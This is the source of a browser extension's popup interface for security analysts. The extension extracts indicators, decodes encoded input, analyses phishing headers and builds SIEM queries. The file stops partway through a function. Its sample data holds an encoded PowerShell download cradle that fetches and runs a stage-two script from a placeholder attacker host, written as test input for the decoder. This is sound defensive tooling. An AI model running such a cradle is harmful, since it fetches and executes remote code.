import { CONFIG } from '../core/config.js';
import { extractIOCs, defang, refang } from '../core/ioc.js';
import { unwrapSecurityUrl } from '../core/urlunwrap.js';
import { decodePowerShell } from '../core/powershell.js';
import { analyzeEmailHeaders } from '../core/emailheader.js';
import { SOC_REF_CATEGORIES, searchSocRef } from '../core/socref.js';
import {
  base64Decode,
  base64Encode,
  urlDecode,
  urlEncode,
  hexDecode,
  hexEncode,
  htmlDecode,
  htmlEncode,
  inspectJwt,
  parseTimestamp,
  calculateCidr,
  autoDetectInput,
  RECIPE_STEPS,
  runRecipe,
} from '../core/decoders.js';
import {
  BUILTIN_PROVIDERS,
  isSafeHttpUrl,
  validateCustomProvider,
  buildLookupUrl,
  getProvidersForIoc,
} from '../core/lookups.js';
import {
  DEFAULT_FIELD_MAP,
  buildSplunkQuery,
  buildKqlQuery,
  buildElasticQuery,
  buildCrowdStrikeQuery,
  buildCaseNotes,
  exportMarkdownReport,
  exportCsv,
  exportJson,
} from '../core/exporters.js';
import {
  LICENSE_STORAGE_KEY,
  DEV_PREVIEW_STORAGE_KEY,
  isProActive,
  getEffectiveLimits,
  activateLicense,
  validateLicense,
  deactivateLicense,
} from '../core/license.js';
import { storage } from './storage.js';
import { el, clearEl, setText } from './dom.js';

const PENDING_ACTION_KEY = 'triagedeck_pending_action';
const PREFS_KEY = 'triagedeck_prefs';
const SITE_SCAN_ORIGINS = ['http://*/*', 'https://*/*'];

const SAMPLE_ALERT = `Alert: Suspicious outbound C2 beacon observed at 2026-12-10T14:02:11Z
Source Host: 10.24.18.92 (internal workstation)
Remote C2: 198[.]51[.]100[.]42 and hxxps[:]//telemetry-cdn[.]bad-actor[.]xyz/api/v2/checkin.php
Wrapped Link: https://nam12.safelinks.protection.outlook.com/?url=https%3A%2F%2Flogin-portal.bad-actor.xyz%2Fauth
Secondary IPv6: 2001:4860:4860::8844
Phishing sender: billing-update[at]invoices-secure[.]io
Payload SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855
Related Vulnerability: CVE-2026-21409
ATT&CK Technique: T1059.001 (PowerShell) and T1566.002`;

const SAMPLE_JWT = 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJzZWNvcHMtYW5hbHlzdCIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTcwMDAwMDAwMCwiZXhwIjoxNzAwMDAzNjAwfQ.';

const SAMPLE_POWERSHELL = `powershell.exe -NoP -NonI -W Hidden -EncodedCommand ${(() => {
  const script = "IEX (New-Object Net.WebClient).DownloadString('https://telemetry-cdn.bad-actor.xyz/stage2.ps1'); Start-Process certutil -ArgumentList '-decode'";
  let bytes = '';
  for (let i = 0; i < script.length; i += 1) {
    const code = script.charCodeAt(i);
    bytes += String.fromCharCode(code & 0xff, (code >> 8) & 0xff);
  }
  return btoa(bytes);
})()}`;

const SAMPLE_PHISH_HEADERS = `Return-Path: <bounce@mailer-promo-ru.example>
Received: from edge-mx.corp-target.com (10.12.4.18) by mailbox02.corp-target.com with ESMTPS; Thu, 10 Dec 2026 14:05:29 +0000
Received: from mail-relay01.mailer-promo-ru.example ([198.51.100.77]) by edge-mx.corp-target.com with ESMTP id a8f29c1; Thu, 10 Dec 2026 14:05:12 +0000
Authentication-Results: mx.corp-target.com; spf=fail (sender IP is 198.51.100.77) smtp.mailfrom=mailer-promo-ru.example; dkim=fail (signature did not verify); dmarc=fail (p=REJECT) header.from=micros0ft-support-portal.xyz
Received-SPF: fail (corp-target.com: domain of mailer-promo-ru.example does not designate 198.51.100.77 as permitted sender)
From: "Microsoft 365 Security" <alert@micros0ft-support-portal.xyz>
Reply-To: <verify-creds@urgent-reset-help.top>
To: employee@corp-target.com
Subject: URGENT: Unusual sign-in detected - Action Required
Date: Thu, 10 Dec 2026 14:05:12 +0000
Message-ID: <9941283.phish@mailer-promo-ru.example>
X-Originating-IP: [198.51.100.77]
X-MS-Exchange-Organization-SCL: 6`;

const state = {
  activeTab: 'extract',
  rawText: '',
  extraction: { items: [], counts: { total: 0 } },
  selectedIds: new Set(),
  filterType: 'all',
  searchQuery: '',
  defangDisplay: true,
  hidePrivate: false,
  unwrapLinks: true,
  sourceLabel: 'Manual Input',

  decodeInput: '',
  lastDecodeOutput: '',
  pipelineSteps: ['url_decode', 'base64_decode'],

  socView: 'headers',
  socRefCat: 'all',
  socRefQuery: '',

  queryFormat: 'splunk',
  includeAttribution: true,

  license: null,
  devPreviewPro: false,
  prefs: {
    theme: 'dark',
    disabledProviders: [],
    customProviders: [],
    savedRecipes: [],
    fieldOverrides: {
      splunk: { ...DEFAULT_FIELD_MAP.splunk },
      kql: { ...DEFAULT_FIELD_MAP.kql },
      elastic: { ...DEFAULT_FIELD_MAP.elastic },
      crowdstrike: { ...DEFAULT_FIELD_MAP.crowdstrike },
    },
  },
};

const dom = {};

function cacheDom() {
  const ids = [
    'plan-pill', 'theme-toggle', 'tab-badge-extract',
    'status-banner', 'status-banner-text', 'status-banner-close',
    'btn-scan-tab', 'btn-paste-extract', 'btn-sample-extract', 'btn-clear-extract',
    'btn-toggle-input', 'extract-input', 'filter-chips', 'ioc-search',
    'toggle-defang', 'toggle-hide-private', 'toggle-unwrap-links', 'toggle-select-all',
    'selection-summary', 'visible-summary', 'ioc-list',
    'btn-copy-all', 'btn-copy-selected', 'btn-batch-lookup', 'btn-send-queries',
    'btn-decode-paste', 'btn-decode-sample-jwt', 'btn-decode-sample-cidr', 'btn-decode-sample-ps', 'btn-decode-clear',
    'decode-input', 'autodetect-bar', 'autodetect-chips',
    'decode-output-card', 'decode-output-title', 'btn-decode-copy', 'btn-decode-swap',
    'btn-decode-extract', 'decode-structured-view', 'decode-text-output',
    'pipeline-step-select', 'btn-pipeline-add', 'btn-pipeline-run', 'pipeline-steps',
    'recipe-name-input', 'btn-recipe-save', 'saved-recipes-row', 'pipeline-trace',
    'soc-view-headers', 'soc-view-ref',
    'btn-header-analyze', 'btn-header-paste', 'btn-header-sample', 'btn-header-clear', 'header-input',
    'header-output-card', 'btn-header-extract-iocs', 'header-auth-pills', 'header-anomalies',
    'header-summary-table', 'header-hops-list',
    'socref-search', 'socref-categories', 'socref-count', 'socref-list',
    'queries-source-summary', 'btn-queries-back', 'queries-free-banner',
    'queries-cap-title', 'queries-cap-desc', 'btn-queries-unlock',
    'query-format-tabs', 'case-notes-form', 'case-attribution-toggle',
    'case-id-input', 'case-verdict-select', 'case-severity-select',
    'case-host-input', 'case-summary-input', 'case-actions-grid',
    'field-overrides-drawer', 'field-overrides-body',
    'query-output-label', 'btn-query-copy', 'btn-query-download', 'query-output',
    'license-card', 'settings-plan-badge', 'settings-license-status', 'pro-price-text',
    'dev-preview-box', 'toggle-dev-pro', 'license-key-input',
    'btn-license-activate', 'btn-license-validate', 'btn-license-deactivate', 'btn-buy-pro',
    'builtin-providers-list', 'custom-provider-name', 'custom-provider-url',
    'custom-provider-types', 'btn-add-custom-provider', 'custom-providers-list',
    'site-perm-row', 'site-perm-status', 'btn-site-perm-toggle',
    'privacy-telemetry-item', 'toast',
  ];
  for (const id of ids) {
    dom[id] = document.getElementById(id);
  }
}

let toastTimer = null;
function showToast(msg) {
  setText(dom['toast'], msg);
  dom['toast'].classList.remove('hidden');
  if (toastTimer) clearTimeout(toastTimer);
  toastTimer = setTimeout(() => {
    dom['toast'].classList.add('hidden');
  }, 2400);
}

function showBanner(msg, level = 'info') {
  setText(dom['status-banner-text'], msg);
  dom['status-banner'].className = `status-banner ${level}`;
}

function hideBanner() {
  dom['status-banner'].className = 'status-banner hidden';
}

function currentIsPro() {
  return isProActive({ license: state.license, devPreviewPro: state.devPreviewPro }, CONFIG);
}

function currentLimits() {
  return getEffectiveLimits({ license: state.license, devPreviewPro: state.devPreviewPro }, CONFIG);
}

async function savePrefs() {
  await storage.set(PREFS_KEY, state.prefs);
}

async function copyText(text, label = 'Copied to clipboard') {
  try {
    await navigator.clipboard.writeText(text);
    showToast(label);
  } catch {
    showToast('Clipboard write blocked — copy manually from box');
  }
}

function openExternalUrl(url) {
  if (!isSafeHttpUrl(url)) {
    showBanner('Blocked unsafe URL protocol.', 'error');
    return;
  }
  if (typeof chrome !== 'undefined' && chrome?.tabs?.create) {
    chrome.tabs.create({ url });
  } else {
    window.open(url, '_blank', 'noopener,noreferrer');
  }
}

function switchTab(tabName) {
  state.activeTab = tabName;
  document.querySelectorAll('.tab-btn').forEach((btn) => {
    const active = btn.dataset.tab === tabName;
    btn.classList.toggle('active', active);
    btn.setAttribute('aria-selected', String(active));
  });
  document.querySelectorAll('.tab-panel').forEach((panel) => {
    panel.classList.toggle('active', panel.id === `panel-${tabName}`);
  });
  if (tabName === 'soc') switchSocView(state.socView);
  if (tabName === 'queries') renderQueriesTab();
  if (tabName === 'settings') renderSettingsTab();
}

function renderPlanStatus() {
  if (CONFIG.FREE_LAUNCH_MODE === true) {
    dom['plan-pill'].textContent = 'FREE';
    dom['plan-pill'].className = 'plan-pill plan-pro';
    dom['plan-pill'].title = '100% Free & Local-First — View Settings';
    dom['license-card']?.classList.add('hidden');
    dom['dev-preview-box']?.classList.add('hidden');
    document.querySelectorAll('.pro-tag').forEach((tag) => tag.classList.add('hidden'));
    if (dom['privacy-telemetry-item']) {
      clearEl(dom['privacy-telemetry-item']);
      dom['privacy-telemetry-item'].appendChild(el('strong', { text: 'Zero Telemetry:' }));
      dom['privacy-telemetry-item'].appendChild(
        document.createTextNode(
          ' No analytics, no tracking, and zero external requests unless you click a Threat Intel link.'
        )
      );
    }
    return;
  }

  dom['license-card']?.classList.remove('hidden');
  document.querySelectorAll('.pro-tag').forEach((tag) => tag.classList.remove('hidden'));

  const pro = currentIsPro();
  const isDevPreview = !CONFIG.POLAR_ORGANIZATION_ID && state.devPreviewPro;

  let pillText = 'FREE';
  let pillClass = 'plan-pill plan-free';
  if (isDevPreview) {
    pillText = 'DEV PRO';
    pillClass = 'plan-pill plan-dev';
  } else if (pro) {
    pillText = 'PRO';
    pillClass = 'plan-pill plan-pro';
  }

  dom['plan-pill'].textContent = pillText;
  dom['plan-pill'].className = pillClass;
  dom['settings-plan-badge'].textContent = pillText;
  dom['settings-plan-badge'].className = pillClass;

  if (isDevPreview) {
    setText(dom['settings-license-status'], 'Local Dev Preview is active — all Pro features unlocked for testing.');
  } else if (pro && state.license) {
    setText(
      dom['settings-license-status'],
      `Pro Active (${state.license.displayKey || 'Verified'}). Unlimited SIEM queries, custom providers, and pipelines unlocked.`
    );
  } else {
    setText(
      dom['settings-license-status'],
      'Free includes unlimited IOC extraction, defang/refang, all single decoders, 5 threat lookups, and up to 3 IOCs per SIEM query.'
    );
  }

  dom['dev-preview-box'].classList.toggle('hidden', Boolean(CONFIG.POLAR_ORGANIZATION_ID));
  dom['toggle-dev-pro'].checked = Boolean(state.devPreviewPro);
  setText(dom['pro-price-text'], CONFIG.PRO_PRICE_DISPLAY);
}

/* ==================== EXTRACT TAB ==================== */

function getFilteredIocs() {
  const q = state.searchQuery.trim().toLowerCase();
  return state.extraction.items.filter((item) => {
    if (state.hidePrivate && item.isPrivate) return false;
    if (state.filterType === 'ip') {
      if (item.type !== 'ipv4' && item.type !== 'ipv6') return false;
    } else if (state.filterType === 'hash') {
      if (item.type !== 'md5' && item.type !== 'sha1' && item.type !== 'sha256') return false;
    } else if (state.filterType !== 'all' && item.type !== state.filterType) {
      return false;
    }
    if (q) {
      return item.value.toLowerCase().includes(q) || item.defanged.toLowerCase().includes(q);
    }
    return true;
  });
}

function runExtraction(text, sourceLabel = state.sourceLabel) {
  state.rawText = text;
  state.sourceLabel = sourceLabel;
  state.extraction = extractIOCs(text, {
    includePrivateIPs: true,
    unwrapLinks: state.unwrapLinks,
  });

  // Clean out selected IDs that no longer exist
  const currentIds = new Set(state.extraction.items.map((i) => i.id));
  for (const id of state.selectedIds) {
    if (!currentIds.has(id)) state.selectedIds.delete(id);
  }

  setText(dom['tab-badge-extract'], String(state.extraction.counts.total));
  renderExtractView();
}

function renderFilterChips() {
  const c = state.extraction.counts;
  const visiblePool = state.hidePrivate
    ? state.extraction.items.filter((i) => !i.isPrivate)
    : state.extraction.items;

  const countBy = (fn) => visiblePool.filter(fn).length;
  const chips = [
    { id: 'all', label: `All (${visiblePool.length})` },
    { id: 'ip', label: `IP (${countBy((i) => i.type === 'ipv4' || i.type === 'ipv6')})` },
    { id: 'domain', label: `Domain (${countBy((i) => i.type === 'domain')})` },
    { id: 'url', label: `URL (${countBy((i) => i.type === 'url')})` },
    { id: 'hash', label: `Hash (${countBy((i) => i.type === 'md5' || i.type === 'sha1' || i.type === 'sha256')})` },
    { id: 'cve', label: `CVE (${countBy((i) => i.type === 'cve')})` },
    { id: 'mitre', label: `MITRE (${countBy((i) => i.type === 'mitre')})` },
    { id: 'email', label: `Email (${countBy((i) => i.type === 'email')})` },
  ];

  clearEl(dom['filter-chips']);
  for (const chip of chips) {
    dom['filter-chips'].appendChild(
      el('button', {
        type: 'button',
        className: `chip${state.filterType === chip.id ? ' active' : ''}`,
        text: chip.label,
        onClick: () => {
          state.filterType = chip.id;
          renderExtractView();
        },
      })
    );
  }
  void c;
}

function renderExtractView() {
  renderFilterChips();
  const filtered = getFilteredIocs();
  const pro = currentIsPro();

  setText(
    dom['selection-summary'],
    `${state.selectedIds.size} selected / ${state.extraction.items.length} total`
  );
  setText(dom['visible-summary'], `Showing ${filtered.length}`);

  const allVisibleSelected = filtered.length > 0 && filtered.every((i) => state.selectedIds.has(i.id));
  dom['toggle-select-all'].checked = allVisibleSelected;

  clearEl(dom['ioc-list']);

  if (!filtered.length) {
    dom['ioc-list'].appendChild(
      el(
        'div',
        { className: 'empty-state' },
        state.extraction.items.length === 0
          ? 'No IOCs extracted yet. Paste alert text, click "Sample", or run "Scan Active Tab".'
          : 'No IOCs match the active filter or search.'
      )
    );
    return;
  }

  for (const item of filtered) {
    const displayed = state.defangDisplay ? item.defanged : item.value;
    const checkbox = el('input', {
      type: 'checkbox',
      checked: state.selectedIds.has(item.id),
      ariaLabel: `Select ${item.value}`,
      onChange: (e) => {
        if (e.target.checked) state.selectedIds.add(item.id);
        else state.selectedIds.delete(item.id);
        renderExtractView();
      },
    });

    const providers = getProvidersForIoc(item.type, {
      customProviders: state.prefs.customProviders,
      disabledIds: state.prefs.disabledProviders,
      isPro: pro,
    });

    const actionButtons = [
      el('button', {
        type: 'button',
        className: 'lookup-btn',
        text: 'Copy',
        onClick: () => copyText(displayed, `Copied ${item.type.toUpperCase()}`),
      }),
      ...providers.map((prov) =>
        el('button', {
          type: 'button',
          className: `lookup-btn${prov.locked ? ' locked' : ''}`,
          text: prov.locked ? `${prov.name} 🔒` : prov.name,
          title: prov.locked ? 'Pro provider — click to unlock' : `Open ${prov.name}`,
          onClick: () => {
            if (prov.locked) {
              showBanner(`${prov.name} is a Pro Threat Intel lookup. Unlock Pro (${CONFIG.PRO_PRICE_DISPLAY}) in Settings.`, 'warn');
              switchTab('settings');
              return;
            }
            const url = buildLookupUrl(prov, item);
            if (url) openExternalUrl(url);
          },
        })
      ),
    ];

    const unwrappedTitle =
      typeof item.unwrappedFrom === 'string'
        ? `Unwrapped from ${item.unwrappedFrom}`
        : item.unwrappedFrom?.provider
          ? `Unwrapped from ${item.unwrappedFrom.provider}`
          : 'Unwrapped from email security gateway';

    const card = el(
      'div',
      { className: 'ioc-card' },
      el(
        'div',
        { className: 'ioc-card-top' },
        checkbox,
        el('div', { className: 'ioc-value', text: displayed }),
        el(
          'div',
          { className: 'ioc-badges' },
          el('span', { className: `type-badge type-${item.type}`, text: item.type }),
          item.unwrappedFrom
            ? el('span', { className: 'unwrapped-badge', text: 'UNWRAPPED', title: unwrappedTitle })
            : null,
          item.isPrivate ? el('span', { className: 'private-badge', text: 'PRIVATE' }) : null,
          item.count > 1 ? el('span', { className: 'count-badge', text: `×${item.count}` }) : null
        )
      ),
      el('div', { className: 'ioc-actions' }, actionButtons)
    );

    dom['ioc-list'].appendChild(card);
  }
}

function isRestrictedBrowserUrl(url = '') {
  return (
    /^(chrome|edge|brave|vivaldi|opera|about|chrome-extension|devtools|view-source):/i.test(url) ||
    url.startsWith('https://chromewebstore.google.com') ||
    url.startsWith('https://chrome.google.com/webstore')
  );
}

async function executeTabScan(tabId) {
  let results;
  try {
    results = await chrome.scripting.executeScript({
      target: { tabId, allFrames: true },
      func: () => {
        const text = document.body ? document.body.innerText : '';
        return {
          title: document.title || '',
          url: window.location.href || '',
          text: text || '',
        };
      },
    });
  } catch {
    results = await chrome.scripting.executeScript({
      target: { tabId },
      func: () => {
        const text = document.body ? document.body.innerText : '';
        return {
          title: document.title || '',
          url: window.location.href || '',
          text: text || '',
        };
      },
    });
  }

  const frames = (results || []).map((entry) => entry?.result).filter(Boolean);
  if (frames.length === 0) return null;

  const primary = frames[0];
  const seen = new Set();
  const textParts = [];
  for (const frame of frames) {
    const chunk = (frame.text || '').trim();
    if (chunk && !seen.has(chunk)) {
      seen.add(chunk);
      textParts.push(chunk);
    }
  }

  return {
    title: primary.title || '',
    url: primary.url || '',
    text: textParts.join('\n\n'),
  };
}

async function scanActiveTab(explicitTabId = null) {
  if (typeof chrome === 'undefined' || !chrome?.tabs?.query || !chrome?.scripting?.executeScript) {
    showBanner('Active tab scanning is available when loaded in Chrome. Paste text or click Sample to test here.', 'warn');
    return;
  }

  try {
    let targetTab = null;
    if (explicitTabId !== null) {
      targetTab = await chrome.tabs.get(explicitTabId).catch(() => null);
    }
    if (!targetTab) {
      const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
      targetTab = tabs[0] || null;
    }

    if (!targetTab?.id) {
      showBanner('No active webpage found to scan. Focus a normal webpage or paste text manually.', 'warn');
      return;
    }

    if (targetTab.url && isRestrictedBrowserUrl(targetTab.url)) {
      showBanner('Chrome restricts scanning internal browser or Web Store pages. Try scanning a normal web page or paste text manually.', 'warn');
      return;
    }

    if (!targetTab.url && explicitTabId === null) {
      let hasOptionalAccess = false;
      if (chrome.permissions?.contains) {
        hasOptionalAccess = await chrome.permissions.contains({ origins: SITE_SCAN_ORIGINS }).catch(() => false);
      }

      if (!hasOptionalAccess && chrome.permissions?.request) {
        const granted = await chrome.permissions.request({ origins: SITE_SCAN_ORIGINS }).catch(() => false);
        await renderSitePermissionStatus();
        if (!granted) {
          showBanner('Page access was not granted. Click the TriageDeck toolbar icon on that tab, right-click the page → "Scan Page for IOCs in TriageDeck", or enable runtime scan access in Settings.', 'warn');
          return;
        }
        targetTab = (await chrome.tabs.get(targetTab.id).catch(() => null)) || targetTab;
        if (targetTab.url && isRestrictedBrowserUrl(targetTab.url)) {
          showBanner('Chrome restricts scanning internal browser or Web Store pages. Try scanning a normal web page or paste text manually.', 'warn');
          return;
        }
      }
    }

    const data = await executeTabScan(targetTab.id);
    if (!data) {
      showBanner('Could not read page text on this tab.', 'error');
      return;
    }

    const combined = `${data.url}\n${data.text || ''}`;
    dom['extract-input'].value = combined.slice(0, 120000);
    runExtraction(combined, data.title || data.url);
    showBanner(`Scanned tab: ${state.extraction.counts.total} unique IOCs found.`);
  } catch (err) {
    const msg = err?.message || 'Restricted page';
    if (/chrome:\/\/|edge:\/\/|about:|devtools:\/\/|chrome-extension:\/\/|extensions gallery|chromewebstore/i.test(msg)) {
      showBanner('Chrome restricts scanning internal browser or Web Store pages. Try scanning a normal web page or paste text manually.', 'warn');
      return;
    }
    if (/Cannot access contents of|manifest must request permission|Missing host permission|file:\/\//i.test(msg)) {
      showBanner('Cannot scan this tab without tab permission. Click the TriageDeck toolbar icon on this tab, right-click → "Scan Page for IOCs in TriageDeck", or enable 1-Click Scan Access in Settings.', 'warn');
      return;
    }
    showBanner(`Unable to scan tab: ${msg}`, 'error');
  }
}

/* ==================== DECODE TAB ==================== */

function renderAutoDetect() {
  const suggestions = autoDetectInput(state.decodeInput);
  clearEl(dom['autodetect-chips']);
  if (!suggestions.length) {
    dom['autodetect-bar'].classList.add('hidden');
    return;
  }
  dom['autodetect-bar'].classList.remove('hidden');
  for (const s of suggestions) {
    dom['autodetect-chips'].appendChild(
      el('button', {
        type: 'button',
        className: 'chip active',
        text: s.label,
        onClick: () => runDecodeOperation(s.id),
      })
    );
  }
}

function runDecodeOperation(op) {
  const input = dom['decode-input'].value;
  state.decodeInput = input;

  if (op === 'email_header') {
    if (dom['header-input']) dom['header-input'].value = input;
    switchTab('soc');
    switchSocView('headers');
    runHeaderAnalysis();
    return;
  }

  clearEl(dom['decode-structured-view']);
  dom['decode-output-card'].classList.remove('hidden');
  dom['decode-text-output'].classList.remove('hidden');

  try {
    if (op === 'base64_decode') {
      setText(dom['decode-output-title'], 'Base64 Decoded');
      state.lastDecodeOutput = base64Decode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'base64_encode') {
      setText(dom['decode-output-title'], 'Base64 Encoded');
      state.lastDecodeOutput = base64Encode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'url_decode') {
      setText(dom['decode-output-title'], 'URL Decoded');
      state.lastDecodeOutput = urlDecode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'url_encode') {
      setText(dom['decode-output-title'], 'URL Encoded');
      state.lastDecodeOutput = urlEncode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'hex_decode') {
      setText(dom['decode-output-title'], 'Hex Decoded');
      state.lastDecodeOutput = hexDecode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'hex_encode') {
      setText(dom['decode-output-title'], 'Hex Encoded');
      state.lastDecodeOutput = hexEncode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'html_decode') {
      setText(dom['decode-output-title'], 'HTML Entity Decoded');
      state.lastDecodeOutput = htmlDecode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'html_encode') {
      setText(dom['decode-output-title'], 'HTML Entity Encoded');
      state.lastDecodeOutput = htmlEncode(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'refang') {
      setText(dom['decode-output-title'], 'Refanged IOCs');
      state.lastDecodeOutput = refang(input);
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'defang') {
      setText(dom['decode-output-title'], 'Defanged Output');
      state.lastDecodeOutput = defang(input, 'auto');
      setText(dom['decode-text-output'], state.lastDecodeOutput);
    } else if (op === 'powershell') {
      const info = decodePowerShell(input);
      setText(dom['decode-output-title'], 'PowerShell Deobfuscator');
      state.lastDecodeOutput = info.cleaned || info.decodedRaw;
      setText(dom['decode-text-output'], state.lastDecodeOutput);

      dom['decode-structured-view'].appendChild(
        buildKvTable([
          ['Detected Encoding', String(info.encoding || 'unknown').toUpperCase()],
          ['Extracted IOCs', String(info.extractedIocs?.counts?.total ?? info.extractedIocs?.items?.length ?? 0)],
        ])
      );
      if (info.flags && info.flags.length) {
        for (const f of info.flags) {
          dom['decode-structured-view'].appendChild(
            el('div', { className: `warn-pill ${f.level || 'warn'}`, text: f.label })
          );
        }
      } else {
        dom['decode-structured-view'].appendChild(
          el('div', { className: 'warn-pill info', text: 'No high-risk obfuscation or download cradle flags matched.' })
        );
      }
    } else if (op === 'unwrap_url') {
      if (!input.trim()) {
        throw new Error('Paste a wrapped security URL (Safe Links, Proofpoint, Mimecast, etc.) first.');
      }
      const info = unwrapSecurityUrl(input);
      setText(dom['decode-output-title'], 'Email Link Unwrapper');
      const targetUrl = info.unwrapped || info.original || input.trim();
      state.lastDecodeOutput = targetUrl;
      setText(dom['decode-text-output'], targetUrl);

      const rows = [
        [
          'Status',
          info.wrapped
            ? `Unwrapped (${info.layers.length} layer${info.layers.length === 1 ? '' : 's'})`
            : 'Not wrapped by a known gateway',
        ],
        ['Provider', info.provider || info.layers?.[0]?.provider || 'Direct URL'],
        ['Defanged Target', defang(targetUrl, 'url')],
        ['Raw Target', targetUrl],
      ];
      (info.layers || []).forEach((layer, idx) => {
        rows.push([`Layer ${idx + 1} (${layer.provider})`, defang(layer.url, 'url')]);
      });
      dom['decode-structured-view'].appendChild(buildKvTable(rows));
    } else if (op === 'jwt') {
      const info = inspectJwt(input);
      setText(dom['decode-output-title'], 'JWT Inspector');
      state.lastDecodeOutput = JSON.stringify({ header: info.header, payload: info.payload }, null, 2);
      setText(dom['decode-text-output'], state.lastDecodeOutput);

      dom['decode-structured-view'].appendChild(
        el('div', { className: 'warn-pill info', text: info.verificationNote })
      );
      for (const w of info.warnings) {
        dom['decode-structured-view'].appendChild(
          el('div', { className: `warn-pill ${w.level}`, text: w.message })
        );
      }

      const rows = [
        ['Algorithm', String(info.header?.alg || 'unknown')],
        ['Signature', info.signaturePresent ? info.signaturePreview : 'Missing / Empty'],
      ];
      for (const [k, v] of Object.entries(info.timestamps)) {
        rows.push([k.toUpperCase(), `${v.utc} (${v.relative})`]);
      }
      dom['decode-structured-view'].appendChild(buildKvTable(rows));
    } else if (op === 'timestamp') {
      const info = parseTimestamp(input);
      setText(dom['decode-output-title'], 'Timestamp Converter');
      state.lastDecodeOutput = info.utc;
      dom['decode-text-output'].classList.add('hidden');
      dom['decode-structured-view'].appendChild(
        buildKvTable([
          ['Detected', info.detectedFormat],
          ['UTC ISO-8601', info.utc],
          ['Local Time', info.local],
          ['Unix (sec)', String(info.unixSeconds)],
          ['Unix (ms)', String(info.unixMillis)],
          ['Windows FILETIME', String(info.windowsFiletime ?? '')],
          ['Relative', info.relative],
        ])
      );
    } else if (op === 'cidr') {
      renderCidrOutput(input, '');
    }
  } catch (err) {
    setText(dom['decode-output-title'], 'Decoder Error');
    state.lastDecodeOutput = '';
    dom['decode-text-output'].classList.add('hidden');
    dom['decode-structured-view'].appendChild(
      el('div', { className: 'warn-pill danger', text: err?.message || String(err) })
    );
  }
}

function buildKvTable(rows) {
  return el(
    'table',
    { className: 'kv-table' },
    el(
      'tbody',
      {},
      rows.map(([k, v]) => el('tr', {}, el('th', { text: k }), el('td', { text: v })))
    )
  );
}

function renderCidrOutput(cidrText, testIpVal) {
  const info = calculateCidr(cidrText, testIpVal);
  setText(dom['decode-output-title'], `CIDR Subnet: ${info.cidr}`);
  state.lastDecodeOutput = `${info.cidr} (${info.firstUsable} - ${info.lastUsable}, ${info.usableHosts} usable hosts)`;
  dom['decode-text-output'].classList.add('hidden');

  clearEl(dom['decode-structured-view']);
  dom['decode-structured-view'].appendChild(
    buildKvTable([
      ['Network', info.network],
      ['Broadcast', info.broadcast],
      ['Subnet Mask', info.subnetMask],
      ['Wildcard Mask', info.wildcardMask],
      ['First Usable', info.firstUsable],
      ['Last Usable', info.lastUsable],
      ['Usable Hosts', String(info.usableHosts)],
      ['Total Addresses', String(info.totalAddresses)],
    ])
  );

  const testInput = el('input', {
    type: 'text',
    className: 'text-input compact',
    placeholder: 'Test if IP is inside CIDR (e.g. 10.0.0.45)',
    value: testIpVal,
  });
  const resultBadge = el('span', { className: 'muted-text' });
  if (info.containsResult) {
    if (!info.containsResult.valid) {
      resultBadge.textContent = info.containsResult.error;
      resultBadge.style.color = 'var(--rose)';
    } else if (info.containsResult.contained) {
      resultBadge.textContent = '✓ Inside subnet';
      resultBadge.style.color = 'var(--emerald)';
    } else {
      resultBadge.textContent = '✗ Outside subnet';
      resultBadge.style.color = 'var(--rose)';
    }
  }

  const testBtn = el('button', {
    type: 'button',
    className: 'btn btn-secondary btn-xs',
    text: 'Check IP',
    onClick: () => renderCidrOutput(cidrText, testInput.value),
  });

  dom['decode-structured-view'].appendChild(
    el('div', { className: 'cidr-test-row' }, testInput, testBtn, resultBadge)
  );
}

function renderPipeline() {
  clearEl(dom['pipeline-steps']);
  if (!state.pipelineSteps.length) {
    dom['pipeline-steps'].appendChild(el('span', { className: 'muted-text tiny', text: 'No steps added yet.' }));
  } else {
    state.pipelineSteps.forEach((stepId, idx) => {
      const def = RECIPE_STEPS.find((s) => s.id === stepId);
      const pill = el(
        'div',
        { className: 'step-pill' },
        el('span', { text: `${idx + 1}. ${def?.label || stepId}` }),
        idx > 0
          ? el('button', {
              type: 'button',
              text: '←',
              title: 'Move left',
              onClick: () => {
                [state.pipelineSteps[idx - 1], state.pipelineSteps[idx]] = [
                  state.pipelineSteps[idx],
                  state.pipelineSteps[idx - 1],
                ];
                renderPipeline();
              },
            })
          : null,
        el('button', {
          type: 'button',
          text: '×',
          title: 'Remove step',
          onClick: () => {
            state.pipelineSteps.splice(idx, 1);
            renderPipeline();
          },
        })
      );
      dom['pipeline-steps'].appendChild(pill);
    });
  }

  clearEl(dom['saved-recipes-row']);
  for (const recipe of state.prefs.savedRecipes) {
    const loadBtn = el('button', {
      type: 'button',
      className: 'chip',
      text: recipe.name,
      title: `Load ${recipe.steps.join(' → ')}`,
      onClick: () => {
        state.pipelineSteps = [...recipe.steps];
        renderPipeline();
        showToast(`Loaded recipe: ${recipe.name}`);
      },
    });
    const delBtn = el('button', {
      type: 'button',
      className: 'link-btn',
      text: '×',
      title: `Delete ${recipe.name}`,
      onClick: async () => {
        state.prefs.savedRecipes = state.prefs.savedRecipes.filter((r) => r.id !== recipe.id);
        await savePrefs();
        renderPipeline();
      },
    });
    dom['saved-recipes-row'].appendChild(el('span', { className: 'step-pill' }, loadBtn, delBtn));
  }
}

function executePipeline() {
  if (!state.pipelineSteps.length) {
    showToast('Add at least one step to run the pipeline');
    return;
  }
  const res = runRecipe(dom['decode-input'].value, state.pipelineSteps);
  dom['decode-output-card'].classList.remove('hidden');
  clearEl(dom['decode-structured-view']);
  dom['decode-text-output'].classList.remove('hidden');

  if (!res.ok) {
    setText(dom['decode-output-title'], 'Pipeline Error');
    dom['decode-structured-view'].appendChild(
      el('div', { className: 'warn-pill danger', text: res.error })
    );
  } else {
